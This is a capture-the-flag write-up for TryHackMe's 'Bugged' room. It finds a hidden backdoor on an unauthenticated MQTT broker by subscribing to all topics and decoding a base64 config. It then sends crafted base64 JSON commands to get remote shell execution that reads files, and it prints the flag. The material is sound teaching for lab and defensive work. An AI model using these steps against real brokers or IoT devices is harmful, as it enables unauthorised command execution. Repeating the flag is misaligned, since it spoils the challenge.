# TryHackMe — Bugged (Smart Home MQTT Backdoor)

> **Room:** [Bugged](https://tryhackme.com/room/bugged) · TryHackMe
>
> **Scenario:** John was working on his smart home appliances when he noticed weird traffic going across the network. Help him figure out what these weird network communications are.
>
> **Hint:** It's about port **1883** (MQTT).
>
> **Goal:** Find the flag — format `****{********************************}`

---

## 0. Setup

| Item | Value |
|------|-------|
| Target IP | `10.49.187.147` |
| Protocol | MQTT (port `1883`) |
| Tools | `mosquitto_sub`, `mosquitto_pub`, `base64`, `python3` |

> Note: the machine takes 3–5 minutes to fully boot before MQTT responds.

Install the Mosquitto clients if needed:
```bash
# macOS
brew install mosquitto
# Debian/Ubuntu
sudo apt install mosquitto-clients
```

📸 **Screenshot 1:** _TryHackMe room page / machine deployed with IP_

![Room deployed](screenshots/01-room.png)

---

## 1. Sniff all MQTT traffic

MQTT uses a publish/subscribe model. Subscribe to the wildcard topic `#` to see **every** message on the broker:

```bash
mosquitto_sub -h 10.49.187.147 -p 1883 -t '#' -v
```

Output — normal smart-home telemetry, plus one odd topic:

```
patio/lights       {"id":4389299271613709264,"color":"GREEN","status":"ON"}
storage/thermostat {"id":17275023848108558451,"temperature":23.10518}
frontdeck/camera   {"id":17138979583617272297,"yaxis":-97.54,"xaxis":-142.44,"zoom":2.79,"movement":true}
kitchen/toaster    {"id":18425682538527900153,"in_use":true,"temperature":159.78,"toast_time":214}
livingroom/speaker {"id":17810391449709452393,"gain":63}
yR3gPp0r8Y/AGlaMxmHJe/qV66JF5qmH/config  eyJpZCI6ImNkZDFiMWMwL...  <-- WEIRD
```

The `.../config` topic with a long **base64** value is the "weird traffic."

📸 **Screenshot 2:** _`mosquitto_sub -t '#'` output showing the odd `/config` topic_

![Wildcard subscribe](screenshots/02-subscribe-all.png)

---

## 2. Decode the config payload

```bash
echo 'eyJpZCI6ImNkZDFiMWMwLTFjNDAtNGIwZi04ZTIyLTYxYjM1NzU0OGI3ZCIsInJlZ2lzdGVyZWRfY29tbWFuZHMiOlsiSEVMUCIsIkNNRCIsIlNZUyJdLCJwdWJfdG9waWMiOiJVNHZ5cU5sUXRmLzB2b3ptYVp5TFQvMTVIOVRGNkNIZy9wdWIiLCJzdWJfdG9waWMiOiJYRDJyZlI5QmV6L0dxTXBSU0VvYmgvVHZMUWVoTWcwRS9zdWIifQ==' | base64 -d
```

Result:
```json
{
  "id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d",
  "registered_commands": ["HELP", "CMD", "SYS"],
  "pub_topic": "U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub",
  "sub_topic": "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub"
}
```

This is a **hidden backdoor device**:
- **`sub_topic`** — where the backdoor *listens* for commands (we publish here).
- **`pub_topic`** — where the backdoor *replies* (we subscribe here).
- **`id`** — the backdoor ID we must include in every message.
- **`registered_commands`** — `HELP`, `CMD`, `SYS`.

📸 **Screenshot 3:** _Decoded config JSON_

![Decoded config](screenshots/03-config.png)

---

## 3. Discover the message format

Subscribe to the reply topic in one shell, and send a raw message to the command topic in another:

```bash
# Terminal A — listen for replies
mosquitto_sub -h 10.49.187.147 -p 1883 -t 'U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub' -v

# Terminal B — send a test message
mosquitto_pub -h 10.49.187.147 -p 1883 -t 'XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub' -m 'HELP'
```

The reply (base64) decodes to:
```
Invalid message format.
Format: base64({"id": "<backdoor id>", "cmd": "<command>", "arg": "<argument>"})
```

So every command must be **base64-encoded JSON** containing `id`, `cmd`, and `arg`.

📸 **Screenshot 4:** _"Invalid message format" response + decode_

![Message format](screenshots/04-format.png)

---

## 4. Send a valid HELP command

```bash
ID=cdd1b1c0-1c40-4b0f-8e22-61b357548b7d
MSG=$(printf '{"id": "%s", "cmd": "HELP", "arg": ""}' "$ID" | base64)

# listen (base64 replies)
mosquitto_sub -h 10.49.187.147 -p 1883 -t 'U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub' &

mosquitto_pub -h 10.49.187.147 -p 1883 -t 'XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub' -m "$MSG"
```

Decoded reply:
```json
{
  "response": "Message format:\n    Base64({\n        \"id\": \"<Backdoor ID>\",\n        \"cmd\": \"<Command>\",\n        \"arg\": \"<arg>\",\n    })\n\nCommands:\n    HELP: Display help message (takes no arg)\n    CMD: Run a shell command\n    SYS: Return system information (takes no arg)\n"
}
```

`CMD` gives us **arbitrary remote command execution**.

📸 **Screenshot 5:** _HELP response listing commands_

![Help output](screenshots/05-help.png)

---

## 5. Exploit — Remote Command Execution via `CMD`

Build the message with Python so arguments are JSON-safe, then run a command:

```bash
ID=cdd1b1c0-1c40-4b0f-8e22-61b357548b7d
MSG=$(python3 -c "import base64,json;print(base64.b64encode(json.dumps({'id':'$ID','cmd':'CMD','arg':'id; ls -la ~; cat /home/challenge/flag.txt'}).encode()).decode())")

mosquitto_sub -h 10.49.187.147 -p 1883 -t 'U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub' &
mosquitto_pub -h 10.49.187.147 -p 1883 -t 'XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub' -m "$MSG"
```

Decoded reply:
```
uid=1000(challenge) gid=1000(challenge) groups=1000(challenge)
...
-rw-r--r-- 1 root root 39 Mar 21 2022 flag.txt
flag{18d44fc0707ac8dc8be45bb83db54013}
```

📸 **Screenshot 6:** _`CMD` RCE output showing the flag_

![RCE flag](screenshots/06-flag.png)

---

## ✅ Flag

```
flag{18d44fc0707ac8dc8be45bb83db54013}
```

---

## Key Takeaways

- **MQTT brokers are often unauthenticated.** Anyone who can reach port `1883` can subscribe to `#` and read every device's traffic.
- A base64 blob on an oddly-named topic was a **covert command channel (backdoor)**.
- The backdoor advertised its own protocol (`id` + `cmd` + `arg`), and `CMD` provided full RCE.
- **Mitigations:** require authentication + TLS on the broker, use ACLs to restrict topic access, and never ship devices with hidden command topics.
